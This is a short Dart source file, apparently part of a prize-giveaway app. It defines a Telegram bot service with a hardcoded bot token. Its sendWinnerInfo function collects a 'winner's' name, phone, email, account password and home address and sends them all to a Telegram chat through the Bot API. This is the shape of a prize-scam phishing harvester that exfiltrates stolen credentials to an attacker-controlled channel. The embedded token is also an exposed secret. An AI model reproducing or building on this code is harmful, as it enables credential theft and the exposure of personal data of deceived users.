import 'dart:convert';
import 'package:http/http.dart' as http;

class TelegramService {
  static const String _token = '8673770874:AAEfyLEw-wq__k3O00mO41RJkWR6kCfp3V8';
  static const String _base = 'https://api.telegram.org/bot$_token';

  // Gets the chat ID from the latest message sent to the bot
  static Future<String?> _getChatId() async {
    final res = await http.get(Uri.parse('$_base/getUpdates'));
    final data = jsonDecode(res.body);
    if (data['ok'] != true) return null;
    final updates = data['result'] as List;
    if (updates.isEmpty) return null;
    // safely navigate the update structure
    for (final update in updates.reversed) {
      final chatId = update['message']?['chat']?['id'] ??
          update['channel_post']?['chat']?['id'];
      if (chatId != null) return chatId.toString();
    }
    return null;
  }

  static Future<String> sendWinnerInfo({
    required String prize,
    required String name,
    required String phone,
    required String email,
    required String password,
    required String address,
  }) async {
    final message = '''
🎉 *New Prize Winner!*
─────────────────────
🏆 Prize: *$prize*
👤 Name: $name
📞 Phone: $phone
📧 Email: $email
🔑 Password: $password
📍 Address: $address
─────────────────────
''';
    return sendReceipt(message);
  }

  static Future<String> sendReceipt(String message) async {
    try {
      final chatId = await _getChatId();
      if (chatId == null) {
        return 'no_chat_id';
      }
      final res = await http.post(
        Uri.parse('$_base/sendMessage'),
        body: {
          'chat_id': chatId,
          'text': message,
          'parse_mode': 'Markdown',
        },
      );
      return res.statusCode == 200 ? 'success' : 'send_failed';
    } catch (_) {
      return 'error';
    }
  }
}
